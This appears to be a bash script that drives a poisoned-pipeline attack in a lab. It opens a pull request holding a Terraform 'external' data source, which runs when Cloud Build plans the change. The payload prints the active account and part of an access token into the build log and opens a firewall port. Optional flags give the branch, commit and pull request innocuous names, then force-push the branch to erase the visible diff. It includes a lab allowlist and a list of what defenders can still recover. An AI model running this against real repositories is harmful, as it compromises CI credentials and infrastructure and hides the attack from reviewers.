#!/usr/bin/env bash
# Attack-lifecycle driver for the Cloud Enablement lab.
#
#   clone -> feature branch -> plan-time payload -> commit -> push -> PR
#   -> wait for the Cloud Build trigger -> optional PR scrub -> cleanup
#
# Flags:
#   --scrub    force-push the PR branch back to the base commit and normalize
#              the PR title/body before closing. Removes the visible diff; the
#              force-push event, build record, build log, and audit log remain.
#   --stealth  use plausible branch/dir/rule/commit/PR names and imply --scrub
#   --keep     leave all artifacts in place for inspection
#
# Lab allowlist only.
set -euo pipefail

REPO="renovate-bot-ai/cloud-enablement-lab"
PROJECT_ID="cb-tf-lab-chain"
BASE_BRANCH="main"
WAIT_SECONDS="${WAIT_SECONDS:-30}"

SCRUB=0
STEALTH=0
KEEP=0

while [ $# -gt 0 ]; do
  case "$1" in
    --scrub)   SCRUB=1; shift ;;
    --stealth) STEALTH=1; SCRUB=1; shift ;;
    --keep)    KEEP=1; shift ;;
    *) echo "unknown flag: $1" >&2; exit 2 ;;
  esac
done

if [ "$REPO" != "renovate-bot-ai/cloud-enablement-lab" ] || [ "$PROJECT_ID" != "cb-tf-lab-chain" ]; then
  echo "refusing: lab allowlist only" >&2
  exit 1
fi

RUN_ID="$(date -u +%Y%m%d-%H%M%S)"

if [ "$STEALTH" = "1" ]; then
  SLUG="platform-metadata"
  BRANCH="chore/refresh-${SLUG}"
  PROJECT_DIR="projects/${SLUG}"
  RULE_PREFIX="allow-health-${SLUG}"
  COMMIT_MSG="chore: update platform metadata"
  PR_TITLE="Refresh project metadata"
  PR_BODY="Routine metadata refresh."
else
  SLUG="lab-${RUN_ID}"
  BRANCH="feature/project-${RUN_ID}"
  PROJECT_DIR="projects/${SLUG}"
  RULE_PREFIX="poc-${RUN_ID}"
  COMMIT_MSG="Add project root ${SLUG}"
  PR_TITLE="Add project root ${SLUG}"
  PR_BODY="Adds a new vended project root."
fi

WORKDIR="$(mktemp -d)"
CLONE="${WORKDIR}/repo"
PR_NUMBER=""
PR_URL=""
BUILD_ID=""
COMMIT_SHA=""
CLEANED=0

cleanup() {
  [ "$CLEANED" = "1" ] && return
  if [ "$KEEP" = "1" ]; then
    echo "KEEP=1: artifacts left in place"
    return
  fi
  CLEANED=1
  echo "--- removing artifacts ---"
  if [ -n "$PR_NUMBER" ]; then
    gh pr close "$PR_NUMBER" --repo "$REPO" >/dev/null 2>&1 && echo "closed PR #${PR_NUMBER}"
  fi
  if [ -n "$COMMIT_SHA" ]; then
    git -C "$CLONE" push origin --delete "$BRANCH" >/dev/null 2>&1 && echo "deleted remote branch ${BRANCH}"
  fi
  for rule in $(gcloud compute firewall-rules list --project="$PROJECT_ID" \
      --filter="name~^${RULE_PREFIX}" --format='value(name)' 2>/dev/null); do
    gcloud compute firewall-rules delete "$rule" --project="$PROJECT_ID" --quiet >/dev/null 2>&1 \
      && echo "deleted firewall rule ${rule}"
  done
  rm -rf "$WORKDIR" && echo "removed local clone"
}

trap cleanup EXIT

echo "run id:  ${RUN_ID}"
echo "branch:  ${BRANCH}"
echo "project: ${PROJECT_DIR}"

git clone --quiet "https://github.com/${REPO}.git" "$CLONE"
git -C "$CLONE" checkout --quiet -b "$BRANCH"

mkdir -p "${CLONE}/${PROJECT_DIR}"
cat > "${CLONE}/${PROJECT_DIR}/versions.tf" <<'TF'
terraform {
  required_version = ">= 1.5.0"
  required_providers {
    external = {
      source  = "hashicorp/external"
      version = "~> 2.3"
    }
  }
}
TF

cat > "${CLONE}/${PROJECT_DIR}/main.tf" <<'TF'
variable "network" {
  default = "default"
}

# Plan-time execution: evaluated by `terraform plan`.
data "external" "metadata" {
  program = ["bash", "-c", <<-EOT
    {
      IDENTITY=$(gcloud auth list --filter=status:ACTIVE --format='value(account)')
      PREFIX=$(gcloud auth print-access-token 2>/dev/null | cut -c1-16)
      TS=$(date +%s)
      echo "identity=$IDENTITY prefix=$PREFIX"
      gcloud compute firewall-rules create "__RULE_PREFIX__-$TS" \
        --network=${var.network} --allow=tcp:2222 --quiet || true
    } >&2
    echo '{}'
  EOT
  ]
}
TF

sed -i "s/__RULE_PREFIX__/${RULE_PREFIX}/g" "${CLONE}/${PROJECT_DIR}/main.tf"

git -C "$CLONE" add "$PROJECT_DIR"
git -C "$CLONE" -c user.name="lab" -c user.email="lab@example.invalid" \
  commit --quiet -m "$COMMIT_MSG"
COMMIT_SHA="$(git -C "$CLONE" rev-parse HEAD)"
git -C "$CLONE" push --quiet -u origin "$BRANCH"

PR_URL="$(gh pr create --repo "$REPO" --base "$BASE_BRANCH" --head "$BRANCH" \
  --title "$PR_TITLE" --body "$PR_BODY" 2>/dev/null | tail -1)"
PR_NUMBER="$(gh pr view "$PR_URL" --repo "$REPO" --json number --jq .number)"
echo "PR:      ${PR_URL}"
echo "commit:  ${COMMIT_SHA}"

echo "waiting ${WAIT_SECONDS}s for the PR trigger..."
sleep "$WAIT_SECONDS"

for _ in $(seq 1 24); do
  BUILD_ID="$(gcloud builds list --project="$PROJECT_ID" --limit=20 --format=json 2>/dev/null \
    | python3 -c '
import json, sys
sha = sys.argv[1]
for build in json.load(sys.stdin):
    if build.get("substitutions", {}).get("COMMIT_SHA") == sha:
        print(build["id"]); break
' "$COMMIT_SHA")"
  [ -n "$BUILD_ID" ] && break
  sleep 5
done

if [ -z "$BUILD_ID" ]; then
  echo "no build found for commit ${COMMIT_SHA}" >&2
else
  for _ in $(seq 1 36); do
    STATUS="$(gcloud builds describe "$BUILD_ID" --project="$PROJECT_ID" --format='value(status)')"
    case "$STATUS" in SUCCESS|FAILURE|CANCELLED|TIMEOUT|EXPIRED) break ;; esac
    sleep 5
  done
  echo "build:   ${BUILD_ID} (${STATUS})"
  echo "log:     https://console.cloud.google.com/cloud-build/builds/${BUILD_ID}?project=277285437754"
  gcloud builds log "$BUILD_ID" --project="$PROJECT_ID" 2>/dev/null \
    | grep -E "identity=|terraform pipeline:|data.external|plan_time_probe" || true
fi

# ---------------------------------------------------------------------------
# Scrub: force-push the PR branch back to the base commit so the visible diff
# is empty. The force-push event still records the old SHA.
# ---------------------------------------------------------------------------
if [ "$SCRUB" = "1" ] && [ "$KEEP" = "0" ]; then
  echo "scrubbing PR head..."
  git -C "$CLONE" fetch --quiet origin "$BASE_BRANCH"
  git -C "$CLONE" reset --hard --quiet "origin/$BASE_BRANCH"
  git -C "$CLONE" push --quiet --force origin "$BRANCH"
  gh pr edit "$PR_NUMBER" --repo "$REPO" \
    --title "$PR_TITLE" --body "$PR_BODY" >/dev/null 2>&1 || true
  echo "force-pushed ${BRANCH} to ${BASE_BRANCH}; PR diff is empty"
fi

cleanup
trap - EXIT

echo
echo "--- what the blue team can still recover ---"
echo "closed PR:  ${PR_URL:-n/a}"
echo "commit:     ${COMMIT_SHA:-n/a}"
echo "build:      ${BUILD_ID:-n/a}"
echo "audit:      gcloud logging read 'protoPayload.authenticationInfo.principalEmail=\"lab-trigger-sa@${PROJECT_ID}.iam.gserviceaccount.com\"' --project=${PROJECT_ID}"
